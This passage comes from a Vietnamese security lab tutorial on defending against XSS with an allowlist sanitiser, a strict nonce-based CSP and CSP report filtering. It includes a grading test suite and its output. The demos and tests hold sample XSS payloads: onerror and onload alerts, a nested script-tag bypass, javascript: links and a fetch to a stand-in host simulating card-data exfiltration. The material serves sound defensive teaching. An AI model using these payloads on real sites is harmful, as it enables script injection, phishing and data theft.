    output.push(&#96;&lt;/&#36;{openStack.pop()}&gt;&#96;);
  }
  return output.join('');
}

export function renderMarkdownNoteSafe(rawMarkdown) {
  if (typeof rawMarkdown !== 'string') return '';
  <span class="tok-comment">// Bước 1: Chuyển tập con Markdown sang HTML TRƯỚC</span>
  let rendered = rawMarkdown
    .replace(/&#96;([^&#96;]+)&#96;/g, '&lt;code&gt;$1&lt;/code&gt;')
    .replace(/&#92;*&#92;*([^*]+)&#92;*&#92;*/g, '&lt;strong&gt;$1&lt;/strong&gt;')
    .replace(/&#92;*([^*]+)&#92;*/g, '&lt;em&gt;$1&lt;/em&gt;')
    .replace(/&#92;[([^&#92;]]+)&#92;]&#92;(([^)]+)&#92;)/g, '&lt;a href="$2"&gt;$1&lt;/a&gt;');

  <span class="tok-comment">// Bước 2: Làm sạch HTML kết quả theo danh sách trắng</span>
  <span class="tok-comment">// Bước 3: Trả về ngay — KHÔNG biến đổi chuỗi HTML sau khi làm sạch!</span>
  return sanitizeHtmlAllowlist(rendered);
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// VÁ 4 (Bài 2.4): Strict CSP (Nonce + 'strict-dynamic' + Report-Only + Lọc báo cáo)</span>
<span class="tok-comment">// =========================================================================</span>
export function generateCspNonce() {
  return crypto.randomBytes(16).toString('base64');
}

export function createStrictCsp({
  nonce = generateCspNonce(),
  reportOnly = false,
  reportEndpoint = '/api/csp-report',
  trustedTypesPolicy = 'dompurify-policy',
} = {}) {
  const directives = [
    "default-src 'none'",
    &#96;script-src 'nonce-&#36;{nonce}' 'strict-dynamic'&#96;,
    &#96;style-src 'self' 'nonce-&#36;{nonce}'&#96;,
    "img-src 'self' https:",
    "font-src 'self'",
    "connect-src 'self'",
    "object-src 'none'",
    "base-uri 'none'",
    "form-action 'self'",
    "frame-ancestors 'none'",
  ];

  if (trustedTypesPolicy) {
    directives.push("require-trusted-types-for 'script'");
    directives.push(&#96;trusted-types &#36;{trustedTypesPolicy}&#96;);
  }
  if (reportEndpoint) {
    <span class="tok-comment">// report-uri vẫn chạy ở mọi trình duyệt nhưng đã lỗi thời trong CSP3; production nên phát thêm report-to + Reporting-Endpoints</span>
    directives.push(&#96;report-uri &#36;{reportEndpoint}&#96;);
  }

  return {
    headerName: reportOnly ? 'Content-Security-Policy-Report-Only' : 'Content-Security-Policy',
    headerValue: directives.join('; '),
    nonce,
  };
}

function parseCspDirectives(cspHeader) {
  const map = new Map();
  for (const part of cspHeader.split(';')) {
    const tokens = part.trim().split(/&#92;s+/).filter(Boolean);
    if (tokens.length &gt; 0) {
      map.set(tokens[0].toLowerCase(), tokens.slice(1));
    }
  }
  return map;
}

export function evaluateCspAttempt(cspHeader, attempt) {
  const dirs = parseCspDirectives(cspHeader);
  const scriptSrc = dirs.get('script-src') ?? dirs.get('default-src') ?? [];
  const connectSrc = dirs.get('connect-src') ?? dirs.get('default-src') ?? [];
  const baseUri = dirs.get('base-uri') ?? [];
  const objectSrc = dirs.get('object-src') ?? dirs.get('default-src') ?? [];

  const hasStrictDynamic = scriptSrc.includes("'strict-dynamic'");
  const hasNonceOrHash = scriptSrc.some((t) =&gt; t.startsWith("'nonce-") || t.startsWith("'sha"));

  if (attempt.kind === 'inline-script') {
    if (attempt.nonce &amp;&amp; scriptSrc.includes(&#96;'nonce-&#36;{attempt.nonce}'&#96;)) {
      return { allowed: true, reason: 'ALLOWED: valid per-request nonce matched' };
    }
    if (!hasNonceOrHash &amp;&amp; scriptSrc.includes("'unsafe-inline'")) {
      return { allowed: true, reason: "ALLOWED: 'unsafe-inline' without nonce/hash" };
    }
    return { allowed: false, reason: 'BLOCKED: inline script missing valid nonce' };
  }

  if (attempt.kind === 'external-script') {
    if (attempt.nonce &amp;&amp; scriptSrc.includes(&#96;'nonce-&#36;{attempt.nonce}'&#96;)) {
      return { allowed: true, reason: 'ALLOWED: external script carries valid nonce' };
    }
    if (attempt.createdByTrustedScript &amp;&amp; hasStrictDynamic) {
      return { allowed: true, reason: "ALLOWED: propagated dynamically via 'strict-dynamic'" };
    }
    if (hasStrictDynamic) {
      return { allowed: false, reason: "BLOCKED: 'strict-dynamic' ignores host allowlists for parser-inserted scripts" };
    }
    if (attempt.origin &amp;&amp; scriptSrc.includes(attempt.origin)) {
      return { allowed: true, reason: &#96;ALLOWED: origin &#36;{attempt.origin} in host allowlist&#96; };
    }
    return { allowed: false, reason: 'BLOCKED: external script not authorised by script-src' };
  }

  if (attempt.kind === 'base-tag') {
    if (baseUri.includes("'none'")) {
      return { allowed: false, reason: "BLOCKED: base-uri 'none' stops &lt;base&gt; hijacking" };
    }
    return { allowed: true, reason: 'ALLOWED: base-uri not restricted' };
  }

  if (attempt.kind === 'object') {
    if (objectSrc.includes("'none'")) {
      return { allowed: false, reason: "BLOCKED: object-src 'none' blocks plugin objects" };
    }
    return { allowed: true, reason: 'ALLOWED: object-src not restricted' };
  }

  if (attempt.kind === 'connect') {
    if (connectSrc.includes("'self'") &amp;&amp; attempt.sameOrigin) {
      return { allowed: true, reason: "ALLOWED: same-origin fetch matches connect-src 'self'" };
    }
    if (attempt.origin &amp;&amp; connectSrc.includes(attempt.origin)) {
      return { allowed: true, reason: &#96;ALLOWED: origin &#36;{attempt.origin} in connect-src&#96; };
    }
    return { allowed: false, reason: &#96;BLOCKED: connect-src denies exfiltration to &#36;{attempt.origin ?? 'unknown'}&#96; };
  }

  return { allowed: false, reason: 'BLOCKED: unknown attempt kind' };
}

const NOISE_PREFIXES = ['chrome-extension:', 'moz-extension:', 'safari-extension:', 'about:'];

export function sanitizeCspReport(rawPayload) {
  const report = rawPayload?.['csp-report'] ?? rawPayload;
  if (!report || typeof report !== 'object') return null;

  const blockedUri = String(report['blocked-uri'] ?? report.blockedURL ?? '');
  const sourceFile = String(report['source-file'] ?? report.sourceFile ?? '');
  if (
    NOISE_PREFIXES.some((p) =&gt; blockedUri.startsWith(p) || sourceFile.startsWith(p))
  ) {
    return null; <span class="tok-comment">// Loại bỏ nhiễu từ tiện ích trình duyệt</span>
  }

  const stripQueryAndHash = (rawUrl) =&gt; {
    try {
      const u = new URL(String(rawUrl));
      return &#96;&#36;{u.origin}&#36;{u.pathname}&#96;;
    } catch {
      return String(rawUrl).split(/[?#]/)[0];
    }
  };

  return {
    documentUri: stripQueryAndHash(report['document-uri'] ?? report.documentURL ?? ''),
    violatedDirective: String(report['violated-directive'] ?? report.effectiveDirective ?? ''),
    blockedUri: stripQueryAndHash(blockedUri),
    scriptSample: String(report['script-sample'] ?? report.sample ?? '').slice(0, 40),
  };
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// Demo tự kiểm chứng khi chạy trực tiếp (bỏ qua khi 03-bo-test-cham-diem.mjs import)</span>
<span class="tok-comment">// =========================================================================</span>
if (process.argv[1] &amp;&amp; path.resolve(process.argv[1]) === fileURLToPath(import.meta.url)) {
  const db = new DatabaseSync(':memory:');
  db.exec('CREATE TABLE comments (id INTEGER PRIMARY KEY AUTOINCREMENT, author TEXT, body TEXT);');
  const ins = db.prepare('INSERT INTO comments (author, body) VALUES (?, ?)');
  ins.run('minh_se', 'Great summary of HTTP headers!');
  ins.run('attacker_01', 'Check &lt;img src=x onerror="alert(1)"&gt;');

  try {
    console.log('=== [1] SAFE RENDERING (Stored + Reflected + DOM text sink) ===');
    const safe1 = renderSearchAndCommentsSafe(db, {
      rawQuery: '"&gt;&lt;svg onload=alert("REFLECTED")&gt;',
      rawHash: '#%3Cimg%20src=x%20onerror=alert(%22DOM_XSS%22)%3E',
    });
    console.log('Banner:', safe1.searchBanner);
    console.log('Comments:&#92;n' + safe1.commentList);
    console.log('DOM sink:', safe1.domNoticeTextNode.sink, '=&gt;', safe1.domNoticeTextNode.renderedHtmlPreview);

    console.log('&#92;n=== [2] SAFE REACT / NEXT.JS HELPERS ===');
    const safe2 = renderAuthorCardAndJsonLdSafe(
      { name: 'An Nguyen', website: ' &#92;tJaVaScRiPt:alert("HREF_XSS")' },
      { className: 'author-link', onClick: 'steal()', dangerouslySetInnerHTML: { __html: 'bad' } },
      { title: 'Week 2 Notes', author: '&lt;/script&gt;&lt;img src=x onerror=alert(1)&gt;' }
    );
    console.log('Link HTML:', safe2.linkHtml);
    console.log('JSON-LD:', safe2.jsonLdTag);

    console.log('&#92;n=== [3] SAFE MARKDOWN -&gt; ALLOWLIST SANITISE ===');
    const mdSample = [
      '**Summary** &lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("NESTED_BYPASS")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;',
      '&lt;details open ontoggle=alert(1)&gt;Click&lt;/details&gt;',
      '[Bad](javascript:document.location="https://evil.example/phish") &amp; [Docs](https://owasp.org/)',
      '&lt;a id="APP_CONFIG" href=&quot;https://evil.example/api&quot;&gt;clobber&lt;/a&gt;',
    ].join(' | ');
    console.log(renderMarkdownNoteSafe(mdSample));

    console.log('&#92;n=== [4] STRICT CSP + REPORT SANITISER ===');
    const csp = createStrictCsp({ reportOnly: false });
    console.log('Header:', csp.headerName);
    console.log('Nonce length (base64 chars):', csp.nonce.length);
    console.log('Policy:', csp.headerValue.replaceAll(csp.nonce, '&lt;NONCE&gt;'));
    console.log('Inline without nonce =&gt;', evaluateCspAttempt(csp.headerValue, { kind: 'inline-script' }).reason);
    console.log('Inline with valid nonce =&gt;', evaluateCspAttempt(csp.headerValue, { kind: 'inline-script', nonce: csp.nonce }).reason);
    console.log('Exfil to baways.example =&gt;', evaluateCspAttempt(csp.headerValue, { kind: 'connect', origin: 'https://baways.example', sameOrigin: false }).reason);
    console.log(
      'Sanitized CSP report:',
      sanitizeCspReport({
        'csp-report': {
          'document-uri': 'https://campusnotes.local/reset?token=secret_reset_991',
          'violated-directive': 'script-src',
          'blocked-uri': 'inline',
          'script-sample': 'alert(1)',
        },
      })
    );
  } finally {
    db.close();
  }
}</code></pre>

<div class="out">=== [1] SAFE RENDERING (Stored + Reflected + DOM text sink) ===
Banner: &lt;div class="banner"&gt;Results for: &amp;quot;&amp;gt;&amp;lt;svg onload=alert(&amp;quot;REFLECTED&amp;quot;)&amp;gt;&lt;/div&gt;
Comments:
&lt;li&gt;&lt;strong&gt;minh_se:&lt;/strong&gt; Great summary of HTTP headers!&lt;/li&gt;
&lt;li&gt;&lt;strong&gt;attacker_01:&lt;/strong&gt; Check &amp;lt;img src=x onerror=&amp;quot;alert(1)&amp;quot;&amp;gt;&lt;/li&gt;
DOM sink: textContent =&gt; &lt;div id="notice"&gt;&amp;lt;img src=x onerror=alert(&amp;quot;DOM_XSS&amp;quot;)&amp;gt;&lt;/div&gt;

=== [2] SAFE REACT / NEXT.JS HELPERS ===
Link HTML: &lt;a href="#" class="author-link"&gt;An Nguyen&lt;/a&gt;
JSON-LD: &lt;script type="application/ld+json"&gt;{"title":"Week 2 Notes","author":"&#92;u003c/script&#92;u003e&#92;u003cimg src=x onerror=alert(1)&#92;u003e"}&lt;/script&gt;

=== [3] SAFE MARKDOWN -&gt; ALLOWLIST SANITISE ===
&lt;strong&gt;Summary&lt;/strong&gt; &amp;lt;script&amp;gt;alert(&amp;quot;NESTED_BYPASS&amp;quot;)&amp;lt;/script&amp;gt; | Click | &lt;a href="#" rel="noopener noreferrer ugc nofollow"&gt;Bad&lt;/a&gt; &amp;amp; &lt;a href="https://owasp.org/" rel="noopener noreferrer ugc nofollow"&gt;Docs&lt;/a&gt; | &lt;a href=&quot;https://evil.example/api&quot; rel="noopener noreferrer ugc nofollow"&gt;clobber&lt;/a&gt;

=== [4] STRICT CSP + REPORT SANITISER ===
Header: Content-Security-Policy
Nonce length (base64 chars): 24
Policy: default-src 'none'; script-src 'nonce-&lt;NONCE&gt;' 'strict-dynamic'; style-src 'self' 'nonce-&lt;NONCE&gt;'; img-src 'self' https:; font-src 'self'; connect-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'; require-trusted-types-for 'script'; trusted-types dompurify-policy; report-uri /api/csp-report
Inline without nonce =&gt; BLOCKED: inline script missing valid nonce
Inline with valid nonce =&gt; ALLOWED: valid per-request nonce matched
Exfil to baways.example =&gt; BLOCKED: connect-src denies exfiltration to https://baways.example
Sanitized CSP report: {
  documentUri: 'https://campusnotes.local/reset',
  violatedDirective: 'script-src',
  blockedUri: 'inline',
  scriptSample: 'alert(1)'
}</div>

<h4>Truy vết từng bước output <code>[3]</code>: vì sao <code>&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;</code> biến thành chữ vô hại</h4>
<p>Ở bản khởi đầu bị lỗi, việc xoá cặp <code>&lt;script&gt;&lt;/script&gt;</code> tại chỗ làm <code>&lt;scr</code> và <code>ipt&gt;</code> dính lại thành thẻ sống. Hãy xem <code>sanitizeHtmlAllowlist</code> xử lý từng token trên chuỗi <code>&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("NESTED_BYPASS")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;</code>:</p>
<table>
  <thead>
    <tr><th>Bước</th><th>Token đọc vào</th><th>Nhánh mã chạy</th><th><code>skipDepth</code></th><th>Đẩy vào <code>output</code></th></tr>
  </thead>
  <tbody>
    <tr><td>1</td><td><code>&lt;</code></td><td>Không phải thẻ hợp lệ (không có <code>&gt;</code> trước <code>&lt;</code> kế) → <code>!tagName</code></td><td><code>0</code></td><td><code>&amp;lt;</code></td></tr>
    <tr><td>2</td><td><code>scr</code></td><td>Chữ thường → <code>!tagName</code></td><td><code>0</code></td><td><code>scr</code></td></tr>
    <tr><td>3</td><td><code>&lt;script&gt;</code></td><td><code>STRIP_WITH_CONTENT_TAGS.has('script')</code></td><td><code>0 → 1</code></td><td><em>(bỏ qua)</em></td></tr>
    <tr><td>4</td><td><code>&lt;/script&gt;</code></td><td>Thẻ đóng của <code>skipTag</code> (<code>skipDepth &gt; 0</code>)</td><td><code>1 → 0</code></td><td><em>(bỏ qua)</em></td></tr>
    <tr><td>5</td><td><code>ipt&gt;alert("NESTED_BYPASS")</code></td><td>Chữ thường → <code>escapeHtml(raw)</code></td><td><code>0</code></td><td><code>ipt&amp;gt;alert(&amp;quot;NESTED_BYPASS&amp;quot;)</code></td></tr>
    <tr><td>6</td><td><code>&lt;</code>, <code>/scr</code>, <code>&lt;script&gt;&lt;/script&gt;</code>, <code>ipt&gt;</code></td><td>Lặp lại y hệt cho nửa đóng phía sau</td><td><code>0 → 1 → 0</code></td><td><code>&amp;lt;/script&amp;gt;</code></td></tr>
  </tbody>
</table>
<p>Vì chuỗi kết quả được dựng lại từ đầu từ các token văn bản đã thoát và thẻ trong danh sách trắng, hàm không bao giờ nhả lại nguyên thẻ của kẻ tấn công — hai mảnh <code>&amp;lt;scr</code> và <code>ipt&amp;gt;</code> chỉ ghép thành chữ hiển thị vô hại (<code>&amp;lt;script&amp;gt;…&amp;lt;/script&amp;gt;</code>), không bao giờ thành thẻ <code>&lt;script&gt;</code> chạy được.</p>

<h4>Hiểu rõ <code>'strict-dynamic'</code> và <code>report-uri</code> trong output <code>[4]</code></h4>
<p>Khi đi kèm nonce (hoặc hash) riêng mỗi request, <code>'strict-dynamic'</code> làm hai việc rất hay bị hỏi khi phỏng vấn: thứ nhất, nó buộc trình duyệt CSP3 <strong>bỏ qua <code>'self'</code> và mọi danh sách tên miền (host allowlist)</strong> đối với các thẻ script do bộ phân tích HTML đọc trực tiếp, triệt đường vượt bằng JSONP; thứ hai, nó <strong>lan truyền độ tin cậy động</strong> cho mọi script con được tạo ra lúc chạy (chẳng hạn qua <code>document.createElement('script')</code>) bởi một script vốn đã có nonce hợp lệ — đó chính là nhánh <code>createdByTrustedScript</code> trong <code>evaluateCspAttempt</code>. Vì trình duyệt cũ không hiểu <code>'strict-dynamic'</code>, chính sách trên production hay kèm thêm fallback kiểu <code>'unsafe-inline' https:</code> trong <code>script-src</code> (các trình duyệt CSP3 hiện đại sẽ tự động bỏ qua hai từ khoá này ngay khi thấy có nonce và <code>'strict-dynamic'</code>). Cuối cùng, <code>report-uri /api/csp-report</code> vẫn chạy ở mọi trình duyệt hiện nay nhưng đã bị đánh dấu <strong>lỗi thời (deprecated)</strong> trong CSP3; trên production bạn nên phát thêm <code>report-to csp-endpoint</code> kèm header phản hồi <code>Reporting-Endpoints</code>.</p>

<h4>Bộ test chấm điểm tự động 10 điểm (<code>03-bo-test-cham-diem.mjs</code>)</h4>
<p>Chạy lệnh <code>node --test --test-reporter=spec chay/sec-2-5-lab/03-bo-test-cham-diem.mjs</code>. Để chấm bài bạn tự viết, đổi dòng 18 thành <code>} from './my-fix.mjs';</code>.</p>

<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành chay/sec-2-5-lab/03-bo-test-cham-diem.mjs</span>
<span class="tok-comment">// Chạy: node --test --test-reporter=spec chay/sec-2-5-lab/03-bo-test-cham-diem.mjs</span>
<span class="tok-comment">// Bộ chấm điểm tự động 10 điểm cho Lab 2 (Chương 2: XSS &amp; CSP).</span>
import assert from 'node:assert/strict';
import { after, before, describe, it } from 'node:test';
import { DatabaseSync } from 'node:sqlite';

<span class="tok-comment">// Để chấm bản vá của CHÍNH BẠN, đổi './02-loi-giai-va-chuan.mjs' thành './my-fix.mjs'</span>
import {
  createStrictCsp,
  evaluateCspAttempt,
  renderAuthorCardAndJsonLdSafe,
  renderMarkdownNoteSafe,
  renderSearchAndCommentsSafe,
  safeHref,
  safeJsonLd,
  sanitizeCspReport,
} from './02-loi-giai-va-chuan.mjs';

describe('Lab 2 — Chapter 2 XSS &amp; CSP Defence in Depth (10/10 Rubric)', () =&gt; {
  let db;

  before(() =&gt; {
    db = new DatabaseSync(':memory:');
    db.exec('CREATE TABLE comments (id INTEGER PRIMARY KEY AUTOINCREMENT, author TEXT, body TEXT);');
    const ins = db.prepare('INSERT INTO comments (author, body) VALUES (?, ?)');
    ins.run('minh_se', 'Use &amp; encode &lt;tags&gt; properly');
    ins.run('attacker_01', '&lt;img src=x onerror=alert("STORED")&gt;');
  });

  after(() =&gt; {
    db.close();
  });

  it('1. Neutralizes Stored &amp; Reflected XSS at render time while keeping raw SQLite data intact', () =&gt; {
    const res = renderSearchAndCommentsSafe(db, {
      rawQuery: '"&gt;&lt;svg onload=alert(1)&gt;',
      rawHash: '',
    });
    assert.ok(!res.searchBanner.includes('&lt;svg'), 'Reflected SVG tag must be encoded');
    assert.ok(res.searchBanner.includes('&amp;quot;&amp;gt;&amp;lt;svg'), 'Encoded entities must appear in banner');
    assert.ok(!res.commentList.includes('&lt;img'), 'Stored img tag must be encoded');
    assert.ok(res.commentList.includes('&amp;lt;img src=x onerror=alert(&amp;quot;STORED&amp;quot;)&amp;gt;'));

    <span class="tok-comment">// Kiểm chứng chuỗi gốc trong CSDL KHÔNG bị mã hoá kép lúc lưu</span>
    const storedRow = db.prepare('SELECT body FROM comments WHERE author = ?').get('minh_se');
    assert.equal(storedRow.body, 'Use &amp; encode &lt;tags&gt; properly');
  });

  it('2. Models safe textContent sink for location.hash and verifies escaped preview (no live HTML)', () =&gt; {
    const res = renderSearchAndCommentsSafe(db, {
      rawQuery: '',
      rawHash: '#%3Cimg%20src=x%20onerror=alert(1)%3E',
    });
    <span class="tok-comment">// Mô phỏng trên Node.js: kiểm khớp chuỗi đã thoát; trên trình duyệt thật dùng el.textContent = decodeURIComponent(location.hash.slice(1))</span>
    assert.equal(res.domNoticeTextNode.sink, 'textContent');
    assert.equal(res.domNoticeTextNode.text, '&lt;img src=x onerror=alert(1)&gt;');
    assert.equal(
      res.domNoticeTextNode.renderedHtmlPreview,
      '&lt;div id="notice"&gt;&amp;lt;img src=x onerror=alert(1)&amp;gt;&lt;/div&gt;'
    );
    assert.ok(!res.domNoticeTextNode.renderedHtmlPreview.includes('&lt;img'));
  });

  it('3. safeHref blocks javascript:, obfuscated C0/tab tricks, data:, // and /&#92;&#92; while allowing safe URLs', () =&gt; {
    assert.equal(safeHref('javascript:alert(1)'), '#');
    assert.equal(safeHref(' &#92;u0000&#92;tJaVa&#92;nScRiPt:alert(1)'), '#');
    assert.equal(safeHref('data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;'), '#');
    assert.equal(safeHref('//evil.example/phish'), '#');
    assert.equal(safeHref('/&#92;&#92;evil.example/phish'), '#');
    assert.equal(safeHref('https://owasp.org/Top10/2025/'), 'https://owasp.org/Top10/2025/');
    assert.equal(safeHref('mailto:security@campus.local'), 'mailto:security@campus.local');
    assert.equal(safeHref('/notes/42'), '/notes/42');
  });

  it('4. Blocks dangerous prop spreading and adds rel="noopener noreferrer" to external author links', () =&gt; {
    const res = renderAuthorCardAndJsonLdSafe(
      { name: 'An &lt;script&gt;', website: 'https://github.com/an-se' },
      {
        className: 'bio-link',
        onClick: 'steal()',
        dangerouslySetInnerHTML: { __html: '&lt;img src=x onerror=alert(1)&gt;' },
        __proto__: { polluted: true },
      },
      { title: 'Note' }
    );
    assert.ok(res.linkHtml.includes('class="bio-link"'));
    assert.ok(res.linkHtml.includes('rel="noopener noreferrer"'));
    assert.ok(!res.linkHtml.includes('onClick') &amp;&amp; !res.linkHtml.includes('steal()'));
    assert.ok(!res.linkHtml.includes('dangerouslySetInnerHTML'));
    assert.ok(!res.linkHtml.includes('&lt;script&gt;'));
  });

  it('5. Escapes SSR JSON-LD against &lt;/script&gt; breakout while remaining valid JSON', () =&gt; {
    const payload = {
      title: 'Note',
      author: '&lt;/script&gt;&lt;img src=x onerror=alert(1)&gt;&amp;&#92;u2028&#92;u2029',
    };
    const serialized = safeJsonLd(payload);
    assert.ok(!serialized.includes('&lt;/script&gt;'));
    assert.ok(!serialized.includes('&lt;') &amp;&amp; !serialized.includes('&gt;') &amp;&amp; !serialized.includes('&amp;'));
    assert.ok(serialized.includes('&#92;&#92;u003c/script&#92;&#92;u003e'));
    <span class="tok-comment">// Vẫn phải giải mã JSON.parse về đúng đối tượng ban đầu</span>
    assert.deepEqual(JSON.parse(serialized), payload);
  });

  it('6. Markdown -&gt; allowlist sanitise blocks script/event/javascript: links while keeping safe formatting', () =&gt; {
    const md = [
      '**Bold** and *italic* and &#96;code&#96;',
      '&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("NESTED_BYPASS")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;',
      '&lt;img src=x onerror=alert(1)&gt;',
      '&lt;details open ontoggle=alert(1)&gt;hi&lt;/details&gt;',
      '[Phish](javascript:document.location="https://evil.example/phish")',
      '[OWASP](https://owasp.org/)',
    ].join('&#92;n');
    const clean = renderMarkdownNoteSafe(md);
    assert.ok(clean.includes('&lt;strong&gt;Bold&lt;/strong&gt;'));
    assert.ok(clean.includes('&lt;em&gt;italic&lt;/em&gt;'));
    assert.ok(clean.includes('&lt;code&gt;code&lt;/code&gt;'));
    assert.ok(clean.includes('&lt;a href="https://owasp.org/" rel="noopener noreferrer ugc nofollow"&gt;OWASP&lt;/a&gt;'));
    assert.ok(!clean.includes('&lt;script'));
    assert.ok(!clean.includes('&lt;img'));
    assert.ok(!clean.includes('ontoggle'));
    assert.ok(!clean.includes('javascript:'));
  });

  it('7. Prevents DOM Clobbering by stripping id/name attributes and applies no post-sanitise mutation', () =&gt; {
    const dirty = '&lt;a id="APP_CONFIG" name="config" href="https://owasp.org/" onclick="evil()"&gt;cfg&lt;/a&gt; {{BADGE}}';
    const clean = renderMarkdownNoteSafe(dirty);
    assert.ok(!clean.includes('id='), 'id attribute must be stripped to block DOM Clobbering');
    assert.ok(!clean.includes('name='), 'name attribute must be stripped to block DOM Clobbering');
    assert.ok(!clean.includes('onclick'), 'event handler must be stripped');
    assert.ok(!clean.includes('&lt;img'), 'placeholder must NOT be expanded into HTML after sanitise');
    assert.ok(clean.includes('{{BADGE}}'));
  });

  it('8. Strict CSP generates unique 128-bit nonces and enforces core hardening directives', () =&gt; {
    const csp1 = createStrictCsp();
    const csp2 = createStrictCsp();
    assert.equal(csp1.headerName, 'Content-Security-Policy');
    assert.notEqual(csp1.nonce, csp2.nonce, 'Every request must receive a fresh nonce');
    assert.equal(Buffer.from(csp1.nonce, 'base64').length, 16, 'Nonce must be 128 bits (16 bytes)');
    assert.ok(csp1.headerValue.includes(&#96;script-src 'nonce-&#36;{csp1.nonce}' 'strict-dynamic'&#96;));
    assert.ok(csp1.headerValue.includes("object-src 'none'"));
    assert.ok(csp1.headerValue.includes("base-uri 'none'"));
    assert.ok(csp1.headerValue.includes("frame-ancestors 'none'"));
    assert.ok(csp1.headerValue.includes("connect-src 'self'"));
    assert.ok(!csp1.headerValue.includes("'unsafe-inline'"));
    assert.ok(!csp1.headerValue.includes("'unsafe-eval'"));
  });

  it('9. Strict CSP allows valid nonced scripts while blocking inline XSS, JSONP host bypass, &lt;base&gt; and exfil', () =&gt; {
    const { headerValue, nonce } = createStrictCsp();
    assert.equal(evaluateCspAttempt(headerValue, { kind: 'inline-script', nonce }).allowed, true);
    assert.equal(evaluateCspAttempt(headerValue, { kind: 'inline-script' }).allowed, false);
    assert.equal(
      evaluateCspAttempt(headerValue, { kind: 'external-script', origin: 'https://cdn.example' }).allowed,
      false
    );
    assert.equal(
      evaluateCspAttempt(headerValue, {
        kind: 'external-script',
        origin: 'https://cdn.example',
        createdByTrustedScript: true,
      }).allowed,
      true
    );
    assert.equal(evaluateCspAttempt(headerValue, { kind: 'base-tag' }).allowed, false);
    assert.equal(evaluateCspAttempt(headerValue, { kind: 'object' }).allowed, false);
    assert.equal(
      evaluateCspAttempt(headerValue, { kind: 'connect', origin: 'https://baways.example', sameOrigin: false }).allowed,
      false
    );
    assert.equal(
      evaluateCspAttempt(headerValue, { kind: 'connect', origin: 'https://campusnotes.local', sameOrigin: true }).allowed,
      true
    );
  });

  it('10. Report-Only mode emits safe header and CSP report sanitiser drops extension noise &amp; strips URL tokens', () =&gt; {
    const ro = createStrictCsp({ reportOnly: true, reportEndpoint: '/api/csp-report' });
    assert.equal(ro.headerName, 'Content-Security-Policy-Report-Only');
    assert.ok(ro.headerValue.includes('report-uri /api/csp-report'));

    const noisy = sanitizeCspReport({
      'csp-report': {
        'document-uri': 'https://campusnotes.local/notes',
        'blocked-uri': 'chrome-extension://abcdef/inject.js',
        'violated-directive': 'script-src',
      },
    });
    assert.equal(noisy, null, 'Browser extension noise must be filtered out');

    const cleaned = sanitizeCspReport({
      'csp-report': {
        'document-uri': 'https://campusnotes.local/reset?token=super_secret_jwt_123#frag',
        'blocked-uri': 'https://baways.example/collect?card=4111',
        'violated-directive': 'connect-src',
        'script-sample': 'fetch("https://baways.example")',
      },
    });
    assert.equal(cleaned.documentUri, 'https://campusnotes.local/reset');
    assert.equal(cleaned.blockedUri, 'https://baways.example/collect');
    assert.ok(!cleaned.documentUri.includes('super_secret_jwt_123'));
  });
});</code></pre>

<div class="out">▶ Lab 2 — Chapter 2 XSS &amp; CSP Defence in Depth (10/10 Rubric)
  ✔ 1. Neutralizes Stored &amp; Reflected XSS at render time while keeping raw SQLite data intact (0.67275ms)
  ✔ 2. Models safe textContent sink for location.hash and verifies escaped preview (no live HTML) (0.396791ms)
  ✔ 3. safeHref blocks javascript:, obfuscated C0/tab tricks, data:, // and /&#92; while allowing safe URLs (0.372667ms)
  ✔ 4. Blocks dangerous prop spreading and adds rel="noopener noreferrer" to external author links (0.198292ms)
  ✔ 5. Escapes SSR JSON-LD against &lt;/script&gt; breakout while remaining valid JSON (0.478875ms)
  ✔ 6. Markdown -&gt; allowlist sanitise blocks script/event/javascript: links while keeping safe formatting (0.527583ms)
  ✔ 7. Prevents DOM Clobbering by stripping id/name attributes and applies no post-sanitise mutation (0.098667ms)
  ✔ 8. Strict CSP generates unique 128-bit nonces and enforces core hardening directives (0.330125ms)
  ✔ 9. Strict CSP allows valid nonced scripts while blocking inline XSS, JSONP host bypass, &lt;base&gt; and exfil (0.318375ms)
  ✔ 10. Report-Only mode emits safe header and CSP report sanitiser drops extension noise &amp; strips URL tokens (0.204375ms)
✔ Lab 2 — Chapter 2 XSS &amp; CSP Defence in Depth (10/10 Rubric) (5.443709ms)
ℹ tests 10
ℹ suites 1
ℹ pass 10
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 124.88</div>

<h3>🚀 Thử thách thêm (cho người muốn đi xa hơn)</h3>
<ul>
  <li><strong>Thử thách 1 — Strict CSP dùng Hash cho trang tĩnh / SSG:</strong> mở rộng <code>createStrictCsp</code> và <code>evaluateCspAttempt</code> để tính mã băm <code>sha256-...</code> bằng <code>crypto.createHash('sha256').update(scriptBody).digest('base64')</code> giúp các trang tĩnh lưu cache CDN (không xoay được nonce mỗi request) vẫn chạy Strict CSP mà không cần <code>'unsafe-inline'</code>.</li>
  <li><strong>Thử thách 2 — Thử trực tiếp trên trình duyệt cục bộ ở một cổng trống bất kỳ (ví dụ <code>127.0.0.1:18525</code>):</strong> bọc <code>renderSearchAndCommentsSafe</code> và <code>createStrictCsp</code> vào một máy chủ <code>node:http</code> nhỏ chạy trên một cổng cục bộ bất kỳ (ví dụ <code>127.0.0.1:18525</code>), mở bằng Chrome DevTools để soi header <code>Content-Security-Policy</code>, tận mắt thấy trình duyệt chặn script chèn vào và tự gửi báo cáo JSON về <code>/api/csp-report</code> (có giới hạn thân request 16 KB và rate limit).</li>
